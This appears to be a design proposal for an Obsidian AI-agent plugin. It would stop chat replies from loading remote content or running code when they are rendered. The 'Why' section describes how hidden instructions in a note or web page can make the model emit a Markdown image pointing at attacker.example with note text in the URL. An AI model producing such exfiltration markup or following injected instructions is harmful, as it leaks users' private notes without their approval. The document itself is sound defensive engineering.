# Proposal: safe-reply-rendering

## Why

The chat gives the model's text to Obsidian's `MarkdownRenderer` and limits nothing. A note or web page with hidden instructions can make the model write `![](https://attacker.example/?q=<text from your notes>)`: showing the reply would send that request, with no tool call and so no approval card, although a `web_fetch` to the same address asks. The same renderer passes code blocks to the processors of other plugins, so the model's text can become running code. Both break the rule that the agent reaches the network only after the user allowed it, and the README's "The plugin itself makes no network request" (review of 2026-12-15, S1 and S2; issue kinetic-changes #88).

This was read in the code, not yet seen running. The change therefore starts by reproducing it.

## What Changes

- **Reproduce first** (tasks 1.1, 1.2): a local server that logs requests, and throwaway processors in the dev Obsidian, on today's build. A form that does not reproduce gets no work of its own.
- **Nothing in the chat loads from outside the vault by itself**: Markdown images, HTML images, frames, media and styles, YouTube and tweet embeds, `file:`, UNC and protocol-relative addresses. Vault images, audio and video still show, and so do `data:` images.
- **A remote image shows as a link that names its host**, with its alt text. The full address shows on hover; a click opens the browser.
- **Other plugins are not given the chat's external links**, neither ordinary ones nor those shown for remote images or inside a formula. A plugin that fetches something for each link, such as a site icon, would otherwise contact a host the model chose.
- **Code is shown, never run**: fenced, indented and inline code reaches no other plugin's processor, and keeps its highlighting and copy button. This includes Obsidian's own `query` and `base` blocks.
- **Mermaid blocks show as code.** Pick 2a keeps diagrams only if drawing one can load nothing remote. Obsidian 1.15.1's code says it can: image nodes accept `http` and `https` addresses (design.md, Evidence read in Obsidian's code). Task 1.2 confirms it.
- **A note embed shows as a link to the note**, named by its shortest unique label.
- **A formula is drawn only when it holds nothing but commands the plugin knows.** Any other shows as its source, because drawing a formula can itself load an image (found by VERIFY-2). A harmless but rare command may show as source until it is added.
- **HTML shows as text**, except a short list of formatting tags without attributes (`<br>`, `<sub>`, `<details>` and the like).
- The rule holds for everything the chat renders as Markdown: replies, command blocks, the user's message and diffs; live, streaming and reopened. Reasoning and todo items are plain text already and need no change.
- **Fails closed:** when the guard cannot do its work, the text shows as plain text.
- The saved conversation, Copy and Insert keep the text as today.
- README, "Network": what the chat does with remote images.

## Capabilities

### New Capabilities

None.

### Modified Capabilities

- `chat-session`: new requirements for remote content, remote images as links, code, HTML, the plain-text fallback and the log. Changed: "Links to notes in the chat behave as in Obsidian" (note embeds), "The user's message is rendered as Markdown" (note embeds), "The reply streams into the chat" (a scenario with a note embed).

Checked, not changed: `chat-controls` (Copy and Insert use the reply's text, not what is rendered), `chat-commands` (the block is rendered through the same guard), "Reasoning shows collapsed…" (plain text), "Vault paths in a reply show as note links", "A part of the transcript that fails to render…" (its plain-text fallback is reused).

Settings (`plugin-settings`): none added or changed. Log output (`diagnostics-logging`): three new lines from `chat-session`, no rule changed.

## Out of scope

- Notes shown by Obsidian itself, also ones the agent wrote, and the page preview the user opens by hovering a link. Remote images in notes the agent writes are covered by a separate change right after this one, before `editor-action-wrong-note` (#89) (Christoph, 2026-12-15). That change, `agent-note-remote-images` (#91), must cover formulas as well as images: drawing a formula in a note can load an image too.
- Chemistry formulas (`\ce`, `\pu`) drawn in the chat (a feature idea); they show as their source.
- Settings to allow hosts or plugins; a "Load image" or "Draw diagram" button (feature ideas).
- The agent rewriting the `AGENTS` note (review S3); the approval scope of subdomains (S4).
- What a plugin the user installed does with the chat's plain words, or by watching the page after the render: an accepted limit (design.md, Risks).

## Known gaps

- **Fixes:** none in the register; the problem was found by the review of 2026-12-15 (S1, S2).
- **Found, not fixed:** none. An image link in a note the agent wrote loads when Obsidian shows that note, with no card (ADR 0037 lets the agent write without one); the separate change named under Out of scope covers it, so it is not filed as a gap.

## Impact

- **Code:** new `src/core/chat/safe-markdown.ts`, `src/core/chat/safe-formula.ts` and `src/ui/chat/safe-render.ts`; `src/ui/chat/context.ts`, `chat-view.ts`, `chat-view-host.ts`, `markdown-stream.ts`, `user-markdown.ts`, `renderers/blocks.ts`, `src/main.ts`, `styles.css`, `eslint.config.mjs`.
- **Docs:** README, `docs/architecture.md`, AGENTS.md (Pitfalls), [ADR 0051](../../../docs/adr/0051-text-in-the-chat-is-untrusted-when-it-is-rendered.md) (Accepted).
- **Dependencies:** none added.
- **Release:** release-worthy, a fix: 0.16.1 at ARCHIVE if `main` is still at 0.16.0.
